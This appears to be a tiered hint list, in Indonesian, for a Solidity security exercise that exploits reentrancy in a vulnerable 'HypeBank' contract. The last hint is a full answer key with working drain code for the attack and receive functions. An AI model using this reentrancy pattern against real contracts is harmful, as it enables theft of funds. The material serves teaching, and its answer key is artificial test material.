1. Baca `HypeBank.withdrawAll` dan jawab dua hal: apa yang sudah berubah saat HYPE dikirim, dan apa yang belum? Seranganmu hidup di antara dua baris itu.
2. TODO 1 butuh dua panggilan ke `bank`. Untuk mengirim HYPE bersama panggilan, tulis jumlahnya di kurung kurawal: `bank.deposit{value: msg.value}()`. Tanpa itu, setoranmu 0.
3. `receive()` berjalan setiap kali HYPE tiba. Kalau kamu memanggil `bank.withdrawAll()` di sana, bank mengirim lagi, dan `receive()` berjalan lagi. Pikirkan kapan ia harus berhenti.
4. "HYPE transfer failed" berarti tarikan terakhir meminta lebih dari isi bank. Pengiriman itu gagal, dan semua tarikan sebelumnya ikut batal. Periksa isi bank dengan `address(bank).balance` sebelum menarik lagi.
5. Satu tarikan selalu sebesar modalmu. Di dalam `receive()`, `msg.value` adalah HYPE yang baru tiba, jadi angkanya sama. Kalau isi bank tepat sama dengan satu tarikan, tarikan itu masih bisa.
6. TODO 3 memakai cara kirim dari modul 5: `owner.call{value: ...}("")`, lalu periksa hasilnya. Jumlahnya adalah seluruh isi kontrak ini, `address(this).balance`. Letaknya sesudah penarikan.
7. Jawaban penuh. Isi `attack`: `bank.deposit{value: msg.value}();` `bank.withdrawAll();` `(bool ok,) = owner.call{value: address(this).balance}("");` `require(ok, "loot not delivered");`. Isi `receive`: `if (address(bank).balance >= msg.value) bank.withdrawAll();`.
